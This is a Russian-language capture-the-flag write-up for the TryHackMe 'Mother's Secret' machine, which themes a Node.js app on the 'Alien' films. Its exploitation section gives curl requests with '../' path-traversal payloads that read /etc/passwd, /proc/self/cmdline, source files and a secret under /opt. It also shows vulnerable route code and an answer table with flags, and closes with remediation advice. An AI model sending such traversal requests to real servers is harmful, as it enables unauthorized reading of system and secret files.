# Отчёт по машине Mother's Secret (TryHackMe)

## 1. Общая информация

**Легенда:** MU-TH-UR6000 («Mother») — бортовой компьютер корабля «Ностромо» из «Чужого». У атакующего роль «Crew Member» с ограниченным доступом. Цель — повысить привилегии до «Science Officer» и забрать секреты.


## 2. Разведка

### 2.1. Сканирование портов
```
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp open  http    Node.js Express framework
```
- **HTTP-методы:** GET, HEAD, POST, OPTIONS
- **Заголовок:** `Mothers Secret`

### 2.2. Анализ фронтенда
На порту 80 обнаружен **обфусцированный JavaScript**. После деобфускации (через ИИ) восстановлена логика:
- Два WebSocket-роута: `/yaml` и `/nostromo`
- При подключении к **обоим** вызывается `modifyData()`
- В коде зашит Base64-флаг: `VEhNX0ZMQUd7MFJEM1JfOTM3fQ==` → **`THM_FLAG{0RD3R_937}`**
- Навигация стрелками UP/DOWN переключает контент; `value=3` показывает флаг
- Имена: `Crew Member`, `Ash`, `CLASSIFIED`, `Alien Loader`

### 2.3. Анализ файлов задания
Из приложенных файлов:
- **Emergency command override: `100375`**
- Подсказка: «Hitting the routes in the right order makes Mother confused, it might think you are a Science Officer!»
- Вопрос: «Can you guess what is `/api/nostromo/mother/secret.txt`?»


## 3. Эксплуатация

### 3.1. Чтение исходного кода через Path Traversal

**Уязвимый эндпоинт:** `POST /api/nostromo`
```javascript
const filePath = `./public/${file_path}`;  // нет нормализации и проверки
```

**Чтение `/etc/passwd`:**
```bash
curl -X POST http://mother.thm/api/nostromo \
  -H "Content-Type: application/json" \
  -d '{"file_path":"/../../../../../../etc/passwd"}'
```
→ подтверждена уязвимость Path Traversal.

**Чтение `/proc/self/cmdline`:**
```bash
-d '{"file_path":"/../../../../../../proc/self/cmdline"}'
```
→ получен путь приложения:
```
/home/ubuntu/mothers_secret_challenge/server.js
/home/ubuntu/.nvm/versions/node/v20.5.0/bin/node
```

**Чтение `server.js`:**
```javascript
app.use("/api", routeNostromo);
app.use("/yaml", routeYaml);
app.use(express.static(`${__dirname}/public/`));
```
Ключевое: статика раздаётся из `public/`, а роуты `/api` и `/yaml` — отдельные.

### 3.2. Анализ `routes/yaml.js`
```javascript
const isYaml = (filename) => filename.split(".").pop() === "yaml";
export let isYamlAuthenticate = false;

Router.post("/", (req, res) => {
  let file_path = req.body.file_path;
  const filePath = `./public/${file_path}`;
  if (!isYaml(filePath)) { ... return; }
  fs.readFile(filePath, "utf8", (err, data) => {
    if (err) { ... return; }
    isYamlAuthenticate = true;          // ← флаг ставится здесь
    res.status(200).send(yaml.load(data));  // ← небезопасный yaml.load
  });
});
```

**Вывод:** для `isYamlAuthenticate = true` нужен **существующий файл с расширением `.yaml`**.

### 3.3. Получение `isYamlAuthenticate`

Найден файл `100375.yaml` (код экстренного переопределения из брифинга):
```bash
curl -X POST http://mother.thm/yaml \
  -H "Content-Type: application/json" \
  -d '{"file_path":"/../../../../home/ubuntu/mothers_secret_challenge/public/100375.yaml"}'
```

Содержимое:
```yaml
'FOR SCIENCE OFFICER EYES ONLY 
special SECRETS: 
REROUTING TO: api/nostromo
ORDER: 0rd3r937.txt [****]
UNABLE TO CLARIFY.
NO FURTHER ENHANCEMENT.'
```
→ **`isYamlAuthenticate = true`**

### 3.4. Получение `isNostromoAuthenticate`

Из YAML узнали имя следующего файла: **`0rd3r937.txt`**. Читаем его через `/api/nostromo`:
```bash
curl -X POST http://mother.thm/api/nostromo \
  -H "Content-Type: application/json" \
  -d '{"file_path":"0rd3r937.txt"}'
```

Содержимое:
```
Mother
FOR SCIENCE OFFICER EYES ONLY 
SPECIAL ORDER 937 [............
PRIORITORY 1 ****** ENSURE RETURN OF ORGANISM FOR ANALYSIS****]
ALL OTHER CONSIDERATIONS SECONDARY
CREW EXPENDABLE

Flag{REDACTED}
```
→ **`isNostromoAuthenticate = true`**, получен **SPECIAL ORDER 937**.

### 3.5. Доступ к `/api/nostromo/mother`

Проверка в коде:
```javascript
if(!isNostromoAuthenticate || !isYamlAuthenticate){
    res.status(500).json({ status: "Authentication failed", ... });
    return;
}
const filePath = `./mother/${file_path}`;
```

Оба флага `true` → доступ открыт. Читаем `secret.txt`:
```bash
curl -X POST http://mother.thm/api/nostromo/mother \
  -H "Content-Type: application/json" \
  -d '{"file_path":"secret.txt"}'
```
```
Secret: /opt/m0th3r
Classified information.
```

### 3.6. Финальный секрет

```bash
curl -X POST http://mother.thm/api/nostromo/mother \
  -H "Content-Type: application/json" \
  -d '{"file_path":"../../../../opt/m0th3r"}'
```
```
Secret: Flag{REDACTED}
```

---

## 4. Ответы на вопросы задания

| Вопрос | Ответ |
|---|---|
| Номер экстренного переопределения | **100375** |
| Номер специального приказа | **937** |
| Скрытый флаг в роуте Nostromo | **THM_FLAG{0RD3R_937}** |
| Имя Science Officer с правами | **Ash** |
| Содержимое классифицированного ящика «Flag» | **THM_FLAG{0RD3R_937}** |
| Где секрет Mother? | **`/opt/m0th3r`** |
| Что является секретом Mother? | **`Flag{REDACTED}`** |

---

## 5. Цепочка атаки (сводка)

```
1. nmap → 22 (SSH), 80 (Node.js/Express)
2. Деобфускация JS → флаг THM_FLAG{0RD3R_937} + имена (Ash, Alien Loader)
3. Path Traversal в /api/nostromo → /etc/passwd, /proc/self/cmdline → путь приложения
4. Чтение server.js и routes/yaml.js → понимание логики флагов
5. POST /yaml с 100375.yaml → isYamlAuthenticate = true
6. POST /api/nostromo с 0rd3r937.txt → isNostromoAuthenticate = true + Flag{REDACTED}
7. POST /api/nostromo/mother с secret.txt → указатель /opt/m0th3r
8. POST /api/nostromo/mother с ../../../../opt/m0th3r → финальный флаг
```

---

## 6. Уязвимости

### 6.1. Path Traversal — критическая
**Три эндпоинта** конкатенируют пользовательский ввод в путь без нормализации:
- `/yaml` → `./public/${file_path}`
- `/api/nostromo` → `./public/${file_path}`
- `/api/nostromo/mother` → `./mother/${file_path}`

**Последствия:** чтение произвольных файлов (`/etc/passwd`, `/proc/*`, исходный код, `/opt/m0th3r`).

### 6.2. Секреты в открытом виде
Флаг зашит в обфусцированном JS (Base64) и в файлах на диске — клиентская обфускация **не защита**.


## 7. Рекомендации

1. **Нормализовать пути** и проверять, что результат остаётся внутри базовой директории (см. 6.1).
2. **Использовать безопасную схему `js-yaml`** (`FAILSAFE_SCHEMA` / `JSON_SCHEMA`).
3. **Никогда не доверять `req.body`** в путях к файлам — использовать белые списки имён.
4. **Сессионная аутентификация** с проверкой роли на каждый запрос, а не глобальные флаги.
5. **Убрать секреты из клиентского кода** и файлов, доступных статикой.
6. **Ограничить права процесса** Node.js (не читать `/opt`, `/etc` и т.п.).
7. **Не раздавать статику** из директории, где лежат конфиги/секреты.
8. **WAF/фильтры** на `../` — как дополнительный слой (не замена исправлениям).


## 8. Итог

Машина демонстрирует **цепочку из двух уязвимостей** (Path Traversal + небезопасный YAML-парсинг) и **слабую модель аутентификации** на глобальных флагах. Ключевой урок: **обфускация JS не скрывает секреты**, а **конкатенация путей** открывает всю файловую систему. Повышение привилегий «Crew Member → Science Officer» достигается **порядком запросов**, а не взломом пароля — ровно как в брифинге: «Hitting the routes in the right order makes Mother confused».